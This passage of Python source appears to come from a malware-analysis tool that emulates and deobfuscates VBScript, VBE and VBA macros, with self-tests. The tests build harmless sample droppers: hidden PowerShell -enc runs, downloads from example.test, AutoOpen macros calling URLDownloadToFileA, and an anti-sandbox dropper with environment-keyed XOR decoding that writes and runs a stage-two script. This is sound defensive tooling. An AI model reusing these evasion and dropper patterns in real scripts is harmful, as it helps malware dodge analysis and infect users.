        days += [_vb_datetime.date(y, 1, 1) for y in range(today.year - 4, today.year + 1)]
        seen: set[tuple[int, int, int]] = {_VB_DEFAULT_DATE}
        for d in days:
            key = (d.year, d.month, d.day)
            if key not in seen:
                seen.add(key)
                out.append((f"date={d.isoformat()}", {"date": key}))
    if "office" in rs:
        out += [(f"office={v}", {"office": v}) for v in _VBS_ENV_OFFICE if v != "16.0"]
    if "lcid" in rs:
        out += [(f"lcid={v}", {"lcid": v}) for v in _VBS_ENV_LCIDS]
    for var in ("USERNAME", "COMPUTERNAME", "USERDOMAIN"):
        if f"env:{var}" in rs or "env:*" in rs:
            vals = _VBS_ENV_USERS if var == "USERNAME" else ("WORKSTATION", "DESKTOP-01", "CORP", "WORKGROUP")
            out += [(f"{var}={v}", {"vars": {var: v}}) for v in vals]
    return out


def vbs_emulate_keyed(code: str, timeout_s: float | None = None, vba: bool = False,
                      host: str | None = None, max_tries: int = 32) -> dict:
    """``vbs_emulate`` plus environment-keyed retries (adds ``env_key`` when one worked)."""
    timeout = float(timeout_s or LIMITS["emulator_timeout_s"])
    res = vbs_emulate(code, timeout_s=timeout, vba=vba, host=host)
    res["env_key"] = None
    reads = res.get("env_reads") or []
    if not reads or vbs_result_valid(res) or not _VBS_KEY_SIGNAL_RE.search(code or ""):
        return res
    budget = time.monotonic() + max(2.0, 2 * timeout)
    per_try = min(timeout, 3.0)
    tried = 0
    for label, env in _vbs_env_candidates(reads):
        if tried >= max_tries or time.monotonic() > budget:
            break
        tried += 1
        alt = vbs_emulate(code, timeout_s=per_try, vba=vba, host=host, env=env)
        if vbs_result_valid(alt):
            alt["env_key"] = {"key": label, "env": env, "tries": tried}
            return alt
    res["env_tries"] = tried
    return res


def _vba_vipermonkey(code: str, timeout_s: float) -> dict | None:
    """Run ViperMonkey in-process when its Python package is installed (optional).

    Only the importable module is used (never the ``vmonkey`` executable), so no
    subprocess ever receives sample content.  Result actions are mapped to the
    emulator result shape.
    """
    vm = optional_import("vipermonkey.vmonkey") or optional_import("vipermonkey")
    fn = getattr(vm, "process_file", None) if vm is not None else None
    if fn is None:
        return None
    kwargs: dict[str, Any] = {}
    with contextlib.suppress(TypeError, ValueError):
        params = _vb_inspect.signature(fn).parameters
        if "time_limit" in params:
            kwargs["time_limit"] = max(1, int(timeout_s // 60) + 1)
        if "strip_useless" in params:
            kwargs["strip_useless"] = True
    out = None
    for data in (code, code.encode("utf-8", "replace")):
        try:
            out = fn("", "macro.vba", data, **kwargs)
            break
        except Exception:  # noqa: BLE001 - third-party emulator failures are expected
            continue
    if out is None:
        return None
    actions = out[0] if isinstance(out, tuple) and out and isinstance(out[0], list) else out
    res = emu_empty_result()
    if not isinstance(actions, list):
        return res
    for act in actions:
        if not isinstance(act, (list, tuple)) or not act:
            continue
        name = str(act[0])
        params_s = str(act[1]) if len(act) > 1 else ""
        desc = str(act[2]) if len(act) > 2 else ""
        res["objects"].append(f"ViperMonkey: {name}({params_s[:300]}) {desc}".strip())
        low = f"{name} {desc}".lower()
        if any(k in low for k in ("run", "shell", "exec command", "create process", "wscript.shell")):
            res["runs"].append(params_s)
        elif any(k in low for k in ("execute", "eval")):
            res["evals"].append(params_s)
    res["urls"] = emu_urls_in([str(a) for a in actions])
    return res


# --- static fallbacks (no interpreter) ---------------------------------------------
# Used when emulation captured nothing: anti-analysis droppers sometimes defeat
# the emulator, but their decoder is a fixed idiom that can be solved directly.

_VBS_ARR_RE = re.compile(r"(?i)\b(\w+)\s*=\s*Array\(\s*(-?\d+(?:\s*,\s*-?\d+){3,})\s*\)")
_VBS_SPLIT_RE = re.compile(r'(?i)\b(\w+)\s*=\s*Split\(\s*"(-?\d+(?:[;,|\s]+-?\d+){3,})"\s*,\s*"([^"]{1,3})"\s*\)')
_VBS_KEYDIFF_RE = re.compile(r"(?i)\b(\w+)\(\s*(\w+)\s*\)\s*=\s*(?:C(?:Lng|Int|Byte)\(\s*)?(\w+)\(\s*\2\s*\)\s*\)?"
                             r"\s*([-+]|Xor)\s*(?:C(?:Lng|Int|Byte)\(\s*)?(\w+)\(\s*\2\s*\)")
_VBS_XOR_MOD = r"(\d+|\(?\s*UBound\(\s*\w+\s*\)\s*\+\s*1\s*\)?)"
#: ``[Chr(][CLng(]data(i)[)] Xor key(i Mod n)`` (the Chr() may be applied on a later line)
_VBS_XORCHR_RE = re.compile(r"(?i)(?:C(?:Lng|Int|Byte|Dbl)\(\s*)?\b(\w+)\(\s*(\w+)\s*\)\s*\)?\s*Xor\s+"
                            r"(?:C(?:Lng|Int|Byte)\(\s*)?(\w+)\(\s*\(?\s*\2\s+Mod\s+" + _VBS_XOR_MOD + r"\s*\)?\s*\)")
#: ``key(i Mod n) Xor data(i)``
_VBS_XORCHR_REV_RE = re.compile(r"(?i)\b(\w+)\(\s*\(?\s*(\w+)\s+Mod\s+" + _VBS_XOR_MOD + r"\s*\)?\s*\)\s*Xor\s+"
                                r"(?:C(?:Lng|Int|Byte|Dbl)\(\s*)?(\w+)\(\s*\2\s*\)")


_VBS_XOR_HINT_RE = re.compile(r"(?i)\bXor\s+(?:C\w+\(\s*)?\w+\(\s*\(?\s*\w+\s+Mod\b|\bMod\s+[^()\r\n]{1,40}\)\s*\)?\s*Xor\b")


def vbs_static_xor_decode(text: str) -> list[str]:
    """Solve ``Chr(CLng(data(i)) Xor key(i Mod n))`` with ``key(i) = A(i) - B(i)`` statically.

    ``data`` comes from ``Array(...)`` or ``Split("n;n;...", ";")``; the key is
    a literal array or the element-wise difference/sum/xor of two arrays.
    Returns the decoded strings that look like script/command text.
    """
    low = (text or "").lower()
    if "xor" not in low or "chr" not in low or not _VBS_XOR_HINT_RE.search(text):
        return []
    arrays: dict[str, list[int]] = {}
    for m in _VBS_ARR_RE.finditer(text):
        arrays[m.group(1).lower()] = [int(x) for x in re.findall(r"-?\d+", m.group(2))][:_VB_MAX_ARRAY]
    for m in _VBS_SPLIT_RE.finditer(text):
        arrays[m.group(1).lower()] = [int(x) for x in re.findall(r"-?\d+", m.group(2))][:_VB_MAX_ARRAY]
    ops = {"-": lambda x, y: x - y, "+": lambda x, y: x + y, "xor": lambda x, y: x ^ y}
    for m in _VBS_KEYDIFF_RE.finditer(text):
        dst, a, op, b = m.group(1).lower(), m.group(3).lower(), m.group(4).lower(), m.group(5).lower()
        if a in arrays and b in arrays and dst not in arrays:
            arrays[dst] = [ops[op](x, y) for x, y in zip(arrays[a], arrays[b])]
    out: list[str] = []
    uses = [(m.group(1), m.group(3), m.group(4)) for m in _VBS_XORCHR_RE.finditer(text)]
    uses += [(m.group(4), m.group(1), m.group(3)) for m in _VBS_XORCHR_REV_RE.finditer(text)]
    for dname, kname, mod in uses:
        data, key = arrays.get(dname.lower()), arrays.get(kname.lower())
        if not data or not key:
            continue
        n = int(mod) if mod.isdigit() else len(key)
        n = min(n, len(key)) or len(key)
        try:
            dec = "".join(chr((v ^ key[i % n]) & 0xFFFF) for i, v in enumerate(data))
        except (ValueError, OverflowError):
            continue
        if _vbs_text_valid(dec) and dec not in out:
            out.append(dec)
    return out


#: ``Replace(<variable>, "<junk>" | <const var>, "")`` - a run-time filler remover
_VBS_FILLER_REPL_RE = re.compile(r'(?i)\bReplace\(\s*[A-Za-z_]\w*\s*,\s*(?:"((?:[^"\r\n]|""){3,40})"|([A-Za-z_]\w*))'
                                 r'\s*,\s*""\s*[,)]')
_VBS_STR_LIT_RE = re.compile(r'"[^"\r\n]*(?:""[^"\r\n]*)*"')


def vbs_strip_filler(text: str) -> tuple[str, list[str]]:
    """Remove filler tokens that a wrapper ``f = Replace(s, "<junk>" | junkVar, "")`` strips at run time.

    Only fillers that really occur inside several string literals are removed
    (from literals only).  Returns ``(new_text, fillers)``; unchanged when none.
    """
    if not text or "replace" not in text.lower():
        return text, []
    fillers: list[str] = []
    for rm in _VBS_FILLER_REPL_RE.finditer(text):
        if rm.group(1) is not None:
            f = rm.group(1).replace('""', '"')
        else:
            am = re.search(r'(?im)^[ \t:]*(?:Const[ \t]+)?' + re.escape(rm.group(2)) +
                           r'[ \t]*=[ \t]*"((?:[^"\r\n]|""){3,40})"[ \t\r]*(?:$|[:\'])', text)
            if am is None:
                continue
            f = am.group(1).replace('""', '"')
        # a real filler sits inside several other literals
        if f.strip() and f not in fillers and text.count(f) >= 4:
            fillers.append(f)
        if len(fillers) >= 8:
            break
    if not fillers:
        return text, []
    fillers.sort(key=len, reverse=True)

    def _clean(m: re.Match) -> str:
        lit = m.group(0)
        if lit[1:-1].replace('""', '"') in fillers:
            return lit  # the wrapper's own Replace() argument
        for f in fillers:
            lit = lit.replace(f.replace('"', '""'), "")
        return lit
    return _VBS_STR_LIT_RE.sub(_clean, text), fillers


def _vbs_static_children(ctx: Any, layer: Any, text: str, name: str) -> list[Child] | None:
    """Static fallbacks when the emulator captured nothing."""
    kids: list[Child] = []
    for i, dec in enumerate(vbs_static_xor_decode(text)[:8]):
        kids.append(Child(dec.encode("utf-8"), technique="XOR char-code array decode (key = array difference), static",
                          engine=name, kind="script", lang="vbscript", name=f"xor_decoded_{i + 1}.vbs",
                          source=layer.label(), meta={"emulator": name, "capture": "static-xor"}))
    if not kids:
        cleaned, fillers = vbs_strip_filler(text)
        if fillers and cleaned != text:
            kids.append(Child(cleaned.encode("utf-8"), technique="String-literal filler token removal "
                              f"({len(fillers)} filler(s) stripped by a Replace() wrapper)", engine=name,
                              kind="script", lang="vbscript", name="filler_stripped.vbs", source=layer.label(),
                              meta={"emulator": name, "capture": "static-filler", "fillers": fillers[:5]}))
    if kids:
        ctx.audit_event(name, "static-fallback", detail=f"children={len(kids)}")
    return kids or None


def _vbs_merge(a: dict, b: dict | None) -> dict:
    if not b:
        return a
    for k in ("evals", "runs", "urls", "objects", "output"):
        a[k] = _emu_dedupe(list(a.get(k, [])) + list(b.get(k, [])))
    a["files"] = list(a.get("files", [])) + list(b.get("files", []))
    return a


@engine("vbe-decode", tier="python", langs=("vbe",), priority=20)
def _vbs_vbe_engine(ctx: Any, layer: Any) -> list[Child] | None:
    """Decode VBScript.Encode (``#@~^...^#~@``) into plain VBScript."""
    text = layer.text
    if "#@~^" not in text:
        return None
    out = vbe_decode(text)
    if out == text:
        return None
    return [Child(out.encode("utf-8"), technique="VBScript.Encode (Windows Script Encoder) decode",
                  engine="vbe-decode", kind="script", lang="vbscript", name="decoded.vbs",
                  source=layer.label(), meta={k: v for k, v in (layer.meta or {}).items() if k == "host"})]


def _vbs_run_engine(ctx: Any, layer: Any, vba: bool, name: str) -> list[Child] | None:
    text = layer.text
    if "#@~^" in text:
        text = vbe_decode(text)
    t0 = time.time()
    res = vbs_emulate_keyed(text, vba=vba, host=(layer.meta or {}).get("host"))
    if vba:
        with contextlib.suppress(Exception):
            res = _vbs_merge(res, _vba_vipermonkey(text, float(LIMITS["emulator_timeout_s"])))
    ms = int((time.time() - t0) * 1000)
    layer.meta["emulation"] = emu_summary_meta(res)
    ctx.audit_event(name, "emulate", detail=f"evals={len(res['evals'])} runs={len(res['runs'])} "
                    f"urls={len(res['urls'])} files={len(res['files'])} warnings={len(res.get('warnings', []))} "
                    f"error={res['error'] or '-'}", duration_ms=ms)
    for s in res.get("output", [])[:20]:
        if s:
            layer.notes.append(f"Emulator output: {s[:300]}")
    key = res.get("env_key")
    kids = emu_children(ctx, layer, res, name, eval_lang="vbscript")
    if not kids:
        kids = _vbs_static_children(ctx, layer, text, name)
    if key:
        layer.meta["environment_keyed"] = key
        tags = layer.meta.setdefault("tags", [])
        if "environment-keyed" not in tags:
            tags.append("environment-keyed")
        layer.notes.append(f"Environment-keyed decode: output validated only with {key['key']} "
                           f"(after {key['tries']} alternative environment(s))")
        for c in kids or []:
            c.meta = dict(c.meta or {})
            c.meta["env_key"] = key["key"]
            c.meta.setdefault("tags", []).append("environment-keyed")
    return kids


@engine("vbs-emulator", tier="emulation", langs=("vbscript", "vbe"), priority=50)
def _vbs_engine(ctx: Any, layer: Any) -> list[Child] | None:
    """Emulate VBScript/VBE and turn Execute/Run/file captures into layers."""
    return _vbs_run_engine(ctx, layer, vba=False, name="vbs-emulator")


@engine("vba-emulator", tier="emulation", langs=("vba",), priority=50)
def _vba_engine(ctx: Any, layer: Any) -> list[Child] | None:
    """Emulate a VBA macro: run auto-exec entry points (AutoOpen, Document_Open...)."""
    return _vbs_run_engine(ctx, layer, vba=True, name="vba-emulator")


# --- selftests ---------------------------------------------------------------------

_VBS_UNIT_CASES: list[tuple[str, list[str]]] = [
    ('WScript.Echo Chr(72) & ChrW(105) & Chr(&H21) & ChrB(65)', ["Hi!A"]),
    ('WScript.Echo Asc("A"), AscW("B"), AscB("C")', ["65 66 67"]),
    ('WScript.Echo Mid("abcdef", 2, 3) & Mid("abc", 2) & Left("abc", 2) & Right("abc", 2) & Len("hello")', ["bcdbcabbc5"]),
    ('WScript.Echo Replace("aXbXc", "X", "-") & StrReverse("olleh") & Replace("AxA", "a", "b", 1, -1, 1)', ["a-b-chellobxb"]),
    ('a = Split("x,y,z", ","): WScript.Echo UBound(a) & Join(a, "+") & LBound(a)', ["2x+y+z0"]),
    ('WScript.Echo InStr("hello", "l") & InStr(4, "hello", "l") & InStrRev("hello", "l") & InStr("abc", "z")', ["3440"]),
    ('WScript.Echo UCase("ab") & LCase("CD") & "[" & Trim("  x ") & "][" & LTrim(" y") & RTrim("z ") & "]"', ["ABcd[x][yz]"]),
    ('WScript.Echo "[" & Space(2) & String(3, "z") & String(2, 65) & "]"', ["[  zzzAA]"]),
    ('WScript.Echo CStr(12) & CInt("7") + 1 & CLng(2.5) & CDbl("1.5") & CBool(1)', ["12821.5True"]),
    ('WScript.Echo Int(-2.5) & Fix(-2.5) & Abs(-3) & Hex(255) & Oct(8) & Hex(-1)', ["-3-23FF10FFFF"]),
    ('a = Array(1, 2, 3): WScript.Echo UBound(a) & IsArray(a) & IsNumeric("12") & IsNumeric("x") & IsEmpty(q)', ["2TrueTrueFalseTrue"]),
    ('WScript.Echo Eval("1 + 2 * 3") & (7 \\ 2) & (7 Mod 3) & 2 ^ 3 & -2 ^ 2 & 10 / 4', ["7318-42.5"]),
    ('WScript.Echo (5 Xor 3) & (6 And 3) & (4 Or 1) & (Not 0) & (True And False) & (Not True)', ["625-1FalseFalse"]),
    ('x = 0: For i = 1 To 10 Step 3: x = x + i: Next: WScript.Echo x', ["22"]),
    ('For i = 3 To 1 Step -1: s = s & i: Next: WScript.Echo s', ["321"]),
    ('For Each v In Array("a", "b"): s = s & v: Next: WScript.Echo s', ["ab"]),
    ('i = 0\nDo While i < 3\ni = i + 1\nLoop\nWScript.Echo i', ["3"]),
    ('i = 0\nDo\ni = i + 2\nLoop Until i >= 5\nWScript.Echo i', ["6"]),
    ('i = 0\nWhile i < 4\ni = i + 1\nWend\nWScript.Echo i', ["4"]),
    ('x = 0\nDo\nx = x + 1\nIf x = 3 Then Exit Do\nLoop\nWScript.Echo x', ["3"]),
    ('x = 5\nSelect Case x\nCase 1, 2\ny = "a"\nCase 3 To 6\ny = "b"\nCase Else\ny = "c"\nEnd Select\nWScript.Echo y', ["b"]),
    ('Select Case "q"\nCase "z"\ny = 1\nCase Is > "a"\ny = 2\nCase Else\ny = 3\nEnd Select\nWScript.Echo y', ["2"]),
    ('If 1 > 2 Then\nr = "a"\nElseIf 2 > 1 Then\nr = "b"\nElse\nr = "c"\nEnd If\nWScript.Echo r', ["b"]),
    ('If False Then WScript.Echo "no" Else WScript.Echo "yes"', ["yes"]),
    ('Function Add(ByVal a, b)\nAdd = a + b\nb = 100\nEnd Function\nz = 1\nWScript.Echo Add(2, z) & z', ["3100"]),
    ('Sub Inc(ByRef v)\nv = v + 1\nEnd Sub\nn = 1\nInc n\nCall Inc(n)\nWScript.Echo n', ["3"]),
    ('Function F(n)\nIf n <= 1 Then\nF = 1\nExit Function\nEnd If\nF = n * F(n - 1)\nEnd Function\nWScript.Echo F(5)', ["120"]),
    ('Dim a(2)\na(0) = "x": a(2) = "z"\nReDim Preserve a(3)\na(3) = "w"\nWScript.Echo UBound(a) & a(0) & a(3)', ["3xw"]),
    ('Dim m(1, 1)\nm(1, 0) = 5\nWScript.Echo m(1, 0)', ["5"]),
    ('Const K = 3\nWScript.Echo K * 2', ["6"]),
    ('On Error Resume Next\nx = 1 / 0\nWScript.Echo "after"', ["after"]),
    ('Set d = CreateObject("Scripting.Dictionary")\nd.Add "k", "v"\nd("k2") = "v2"\nWScript.Echo d.Item("k") & d("k2") & d.Count & d.Exists("k")', ["vv22True"]),
    ('Set re = New RegExp\nre.Pattern = "[0-9]+"\nre.Global = True\nWScript.Echo re.Replace("a1b22", "#") & re.Test("x9")', ["a#b#True"]),
    ('With CreateObject("Scripting.Dictionary")\n.Add "a", 1\nWScript.Echo .Count\nEnd With', ["1"]),
    ('WScript.Echo Round(2.5) & Round(3.5) & Round(1.234, 2)', ["241.23"]),
    ('s = "a" & _\n "b"\nWScript.Echo s', ["ab"]),
    ('WScript.Echo StrConv("abc", 1) & StrConv("ABC", 2)', ["ABCabc"]),
    ('Execute "WScript.Echo ""ex"""\nExecuteGlobal "g = 5"\nWScript.Echo g', ["ex", "5"]),
    ('WScript.Echo &HFF & " " & &H10 & " " & &HFFFF', ["255 16 -1"]),
    ('WScript.Echo "a" = "a", 1 < 2, "b" > "a", "10" = 10', ["True True True True"]),
    ('WScript.Echo Environ("USERNAME") & CreateObject("WScript.Shell").ExpandEnvironmentStrings("%USERNAME%")', ["useruser"]),
    ('Set d = CreateObject("Scripting.Dictionary")\nCallByName d, "Add", 1, "a", "b"\nWScript.Echo d.Count', ["1"]),
    ('Class Foo\nSub X\nEnd Sub\nEnd Class\nGoTo nowhere\nWScript.Echo "ok"', ["ok"]),
    ('Function J(ParamArray p())\nJ = Join(p, "-")\nEnd Function\nWScript.Echo J(1, 2, 3)', ["1-2-3"]),
    ('WScript.Echo Unescape("%41%u0042") & Escape("a b")', ["ABa%20b"]),
    ('Set n = CreateObject("MSXML2.DOMDocument").createElement("b")\nn.dataType = "bin.base64"\nn.Text = "aGVsbG8="\n'
     'Set s = CreateObject("ADODB.Stream")\ns.Type = 1: s.Open: s.Write n.nodeTypedValue\ns.Position = 0: s.Type = 2\n'
     's.Charset = "us-ascii"\nWScript.Echo s.ReadText', ["hello"]),
    ('x = Split("a b")\nWScript.Echo TypeName(x) & TypeName("s") & TypeName(1) & VarType("s")', ["Variant()StringInteger8"]),
]


@selftest("vbs interpreter: builtins and control structures", "emulators")
def _st_vbs_units() -> None:
    failures = []
    for code, expected in _VBS_UNIT_CASES:
        res = vbs_emulate(code, timeout_s=5)
        if res["output"] != expected or res["error"]:
            failures.append(f"{code!r}: got {res['output']} err={res['error']} warn={res.get('warnings')}")
    assert not failures, "\n".join(failures)


@selftest("vbs emulator: Chr() + Execute + WScript.Shell.Run powershell -enc chain", "emulators")
def _st_vbs_chain() -> None:
    enc = base64.b64encode('Write-Host "hello"'.encode("utf-16-le")).decode()
    inner = f'CreateObject("WScript.Shell").Run "powershell -w hidden -enc {enc}", 0, False'
    outer = "Dim c\nc = " + " & ".join(f"Chr({ord(ch) + 7} - 7)" for ch in inner) + "\nExecute c\n"
    res = vbs_emulate(outer)
    assert res["error"] is None, res["error"]
    assert inner in res["evals"], res["evals"]
    assert any(r.startswith("powershell") and enc in r for r in res["runs"]), res["runs"]
    ctx = AnalysisContext(outer.encode(), "chain.vbs")
    try:
        layer = ctx.add_layer(outer.encode())
        layer.kind, layer.lang = "script", "vbscript"
        kids = _vbs_engine(ctx, layer) or []
        assert any(k.lang == "vbscript" and b"WScript.Shell" in k.data for k in kids)
        assert any(k.lang == "powershell" and b'Write-Host "hello"' in k.data for k in kids), kids
    finally:
        ctx.cleanup()


@selftest("vbs emulator: mocks capture URL, drop, registry, VBA AutoOpen Shell", "emulators")
def _st_vbs_mocks() -> None:
    code = ('Set h = CreateObject("MSXML2.ServerXMLHTTP")\nh.Open "GET", "http://example.test/p.bin", False\nh.Send\n'
            'Set s = CreateObject("ADODB.Stream")\ns.Type = 1\ns.Open\ns.Write h.responseBody\n'
            's.SaveToFile "C:\\Users\\Public\\p.bin", 2\nSet f = CreateObject("Scripting.FileSystemObject")\n'
            'Set t = f.CreateTextFile(f.GetSpecialFolder(2) & "\\x.vbs", True)\nt.WriteLine "MsgBox ""hello"""\nt.Close\n'
            'CreateObject("WScript.Shell").RegWrite "HKCU\\Software\\NPA\\v", "1"\n'
            'GetObject("winmgmts:root\\cimv2:Win32_Process").Create "calc.exe"\n'
            'CreateObject("Shell.Application").ShellExecute "cmd.exe", "/c echo hello", "", "open", 0\nWScript.Quit\n'
            'WScript.Echo "unreachable"')
    res = vbs_emulate(code)
    assert res["error"] is None and not res["output"], res
    assert "http://example.test/p.bin" in res["urls"]
    assert "calc.exe" in res["runs"] and "cmd.exe /c echo hello" in res["runs"], res["runs"]
    files = {f["path"]: base64.b64decode(f["data_b64"]) for f in res["files"]}
    assert any(p.endswith("x.vbs") and b'MsgBox "hello"' in d for p, d in files.items()), files
    assert any("RegWrite" in o for o in res["objects"])
    vba = ('Attribute VB_Name = "Module1"\nPrivate Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" '
           '(ByVal a As Long, ByVal b As String, ByVal c As String, ByVal d As Long, ByVal e As Long) As Long\n'
           'Sub AutoOpen()\n    Dim cmd As String\n    cmd = "cmd /c " & "echo hello"\n'
           '    URLDownloadToFileA 0, "http://example.test/v.exe", Environ("TEMP") & "\\v.exe", 0, 0\n'
           '    Shell cmd, vbHide\n    Debug.Print "done"\nEnd Sub\n')
    res = vbs_emulate(vba, vba=True)
    assert res["runs"] == ["cmd /c echo hello"], res
    assert "http://example.test/v.exe" in res["urls"] and res["output"] == ["done"]


@selftest("vbs emulator: step budget, timeout and recursion cap", "emulators")
def _st_vbs_limits() -> None:
    t0 = time.time()
    res = vbs_emulate("WScript.Echo \"a\"\nDo\nx = x + 1\nLoop", timeout_s=1)
    assert res["error"] and ("timeout" in res["error"] or "budget" in res["error"]), res["error"]
    assert res["output"] == ["a"] and time.time() - t0 < 10
    res = vbs_emulate("Do\nLoop", max_steps=5000)
    assert res["error"] and "budget" in res["error"]
    res = vbs_emulate("Function R(n)\nR = R(n + 1)\nEnd Function\nx = R(1)\nWScript.Echo \"survived\"")
    assert res["output"] == ["survived"], res
    res = vbs_emulate("s = \"x\"\nDo\ns = s & s\nLoop")
    assert res["error"] and "memory" in res["error"], res["error"]


def _wse_test_encode(plain: str) -> str:
    """Test-only Windows Script Encoder (inverse of the decoding tables)."""
    inverse = [{} for _ in range(3)]
    for k in range(3):
        for c in range(9, 128):
            if c == 9 or 31 < c < 128 and c not in (60, 62, 64):
                inverse[k][_WSE_TABLES[k][c - 9]] = chr(c)
    esc = {"@": "@$", "<": "@!", ">": "@*", "\r": "@#", "\n": "@&"}
    out = []
    idx = -1
    for ch in plain:
        if ord(ch) < 128:
            idx += 1
        enc = inverse[_WSE_PICK[idx % 64]].get(ch, ch)
        out.append(esc.get(enc, enc))
    return "#@~^AAAAAA==" + "".join(out) + "AAAAAA==^#~@"


@selftest("vbe/jse: Windows Script Encoder decode roundtrip", "emulators")
def _st_vbe_roundtrip() -> None:
    plain = 'Dim s\r\ns = "hello <world> @ 100%"\r\nWScript.Echo s\t\' tab & co\r\nMsgBox "hello"'
    enc = _wse_test_encode(plain)
    assert "hello" not in enc and enc.startswith("#@~^")
    assert vbe_decode(enc) == plain, vbe_decode(enc)
    assert jse_decode("<script>" + _wse_test_encode("WScript.Echo('x');") + "</script>") == \
        "<script>WScript.Echo('x');</script>"
    res = vbs_emulate(_wse_test_encode('WScript.Echo "hello"'))
    assert res["output"] == ["hello"], res
    # binref's wshenc unit (if installed) must agree with our decoder
    with contextlib.suppress(ImportError):
        from refinery.units.encoding.wshenc import wshenc as _ref_wshenc
        ref = bytes(_ref_wshenc._decoded(_ref_wshenc()._unescape(enc[12:-12].encode("latin-1"))))
        assert ref.decode("latin-1") == plain


@selftest("vba emulator: ViperMonkey (mocked) results merged", "emulators")
def _st_vba_vipermonkey_mock() -> None:
    import types
    fake = types.ModuleType("vipermonkey.vmonkey")
    calls: list = []

    def process_file(container: str, filename: str, data: Any, time_limit: int = 0, strip_useless: bool = False) -> list:
        calls.append(filename)
        return [["Run", "cmd /c echo hello", "Interesting Function Call"],
                ["Execute Command", "WScript.Echo 1", "Execute"],
                ["Download", "http://example.test/vm.bin", "URL"]]
    fake.process_file = process_file  # type: ignore[attr-defined]
    saved = _optional_cache.get("vipermonkey.vmonkey", "__absent__")
    _optional_cache["vipermonkey.vmonkey"] = fake
    try:
        vm = _vba_vipermonkey("Sub AutoOpen()\nEnd Sub", 5)
        assert vm and calls == ["macro.vba"]
        assert vm["runs"] == ["cmd /c echo hello"] and "http://example.test/vm.bin" in vm["urls"]
        ctx = AnalysisContext(b"Sub AutoOpen()\nEnd Sub", "m.vba")
        try:
            layer = ctx.add_layer(b"Sub AutoOpen()\nEnd Sub")
            layer.kind, layer.lang = "script", "vba"
            kids = _vba_engine(ctx, layer) or []
            assert any(k.data == b"cmd /c echo hello" for k in kids)
        finally:
            ctx.cleanup()
    finally:
        if saved == "__absent__":
            _optional_cache.pop("vipermonkey.vmonkey", None)
        else:
            _optional_cache["vipermonkey.vmonkey"] = saved


def _vbs_keyed_sample(payload: str, key_expr: str, key: int) -> str:
    """Benign env-keyed decoder: hex(payload XOR key) decoded with ``key_expr`` and Execute'd."""
    hexs = "".join(f"{ord(c) ^ key:02X}" for c in payload)
    return ("Sub AutoOpen()\n  Dim k, s, i, o\n  k = " + key_expr + "\n  s = \"" + hexs + "\"\n"
            "  For i = 1 To Len(s) Step 2\n    o = o & Chr(CInt(\"&H\" & Mid(s, i, 2)) Xor k)\n  Next\n"
            "  Execute o\nEnd Sub\n")


@selftest("vbs emulator: environment-keyed decode retries (item 18)", "emulators")
def _st_vbs_env_keyed() -> None:
    payload = 'WScript.Echo "hello"'
    office = _vbs_keyed_sample(payload, "CInt(Left(Application.Version, 2))", 14)
    plain = vbs_emulate(office, vba=True)
    assert "office" in plain["env_reads"] and plain["output"] != ["hello"] and not vbs_result_valid(plain)
    res = vbs_emulate_keyed(office, vba=True)
    assert res["output"] == ["hello"] and res["env_key"]["key"] == "office=14.0", res.get("env_key")
    year = _vb_datetime.date.today().year - 1
    dated = _vbs_keyed_sample(payload, "Year(Now) Mod 97", year % 97).replace("Sub AutoOpen()", "Sub Main()") \
        + "Main\n"
    res = vbs_emulate_keyed(dated)
    assert res["output"] == ["hello"] and res["env_key"]["key"] == f"date={year}-01-01", res.get("env_key")
    user = _vbs_keyed_sample(payload, 'Len(CreateObject("WScript.Network").UserName) + 40',
                             len("Administrator") + 40).replace("Sub AutoOpen()", "Sub Main()") + "Main\n"
    res = vbs_emulate_keyed(user)
    assert res["output"] == ["hello"] and res["env_key"]["key"] == "USERNAME=Administrator", res.get("env_key")
    # valid on the first run, or no environment read: no retries
    ok = vbs_emulate_keyed('WScript.Echo "hello " & Environ("USERNAME")')
    assert ok["env_key"] is None and ok["output"] == ["hello user"]
    ctx = AnalysisContext(dated.encode(), "k.vbs")
    try:
        layer = ctx.add_layer(dated.encode())
        layer.kind, layer.lang = "script", "vbscript"
        kids = _vbs_engine(ctx, layer) or []
        assert "environment-keyed" in layer.meta.get("tags", []) and layer.meta["environment_keyed"]["key"]
        assert any(b"WScript.Echo" in k.data and k.meta.get("env_key") for k in kids), kids
    finally:
        ctx.cleanup()


def _vbs_antisandbox_sample(payload: str, take_drop_path: bool = True) -> str:
    """Benign anti-sandbox dropper: Timer/Sleep, env length, WMI process count, XOR(A - B) decode."""
    a = [(i * 37 + 101) % 200 + 60 for i in range(16)]
    b = [(i * 11 + 7) % 50 for i in range(16)]
    key = [x - y for x, y in zip(a, b)]
    data = ";".join(str(ord(ch) ^ key[i % 16]) for i, ch in enumerate(payload))
    cond = "ok" if take_drop_path else "Not ok"
    return ("Dim t0, sh, cn, un, ok, w, ps, n, p, k1, k2, k, d, o, i, v, s, fso, pth, f, ex\n"
            "t0 = Timer\nWScript.Sleep 1500\nIf 33 = 40 Then WScript.Quit\n"
            'Set sh = CreateObject("WScript.Shell")\n'
            'cn = sh.ExpandEnvironmentStrings("%COMPUTERNAME%")\nun = sh.ExpandEnvironmentStrings("%USERNAME%")\n'
            "ok = True\nIf Len(cn) < 3 Or Len(un) < 1 Then ok = False\n"
            'On Error Resume Next\nSet w = GetObject("winmgmts:")\n'
            'Set ps = w.ExecQuery("Select * From Win32_Process")\nn = 0\n'
            "For Each p In ps\n  n = n + 1\nNext\nIf Err.Number <> 0 Then ok = False\n"
            "If n > 0 And n < 8 Then ok = False\nIf ps.Count < 20 Then ok = False\nOn Error GoTo 0\n"
            "If Timer - t0 < 1.4 Then ok = False\n"
            f"k1 = Array({', '.join(map(str, a))})\nk2 = Array({', '.join(map(str, b))})\n"
            "ReDim k(15)\nFor i = 0 To 15\n  k(i) = k1(i) - k2(i)\nNext\n"
            f'd = Split("{data}", ";")\nReDim o(UBound(d))\n'
            "For i = 0 To UBound(d)\n  v = CLng(d(i)) Xor k(i Mod 16)\n  o(i) = Chr(v)\nNext\n"
            's = Join(o, "")\n'
            f"If {cond} Then\n"
            '  Set fso = CreateObject("Scripting.FileSystemObject")\n'
            '  pth = fso.GetSpecialFolder(2) & "\\stage2.vbs"\n'
            "  Set f = fso.CreateTextFile(pth, True)\n  f.Write s\n  f.Close\n"
            '  sh.Run """wscript.exe"" //B //NoLogo """ & pth & """", 0, True\n  fso.DeleteFile pth\n'
            'Else\n  ex = Join(Array("E", "x", "e", "c", "u", "t", "e"), "")\n  ExecuteGlobal s\nEnd If\n')


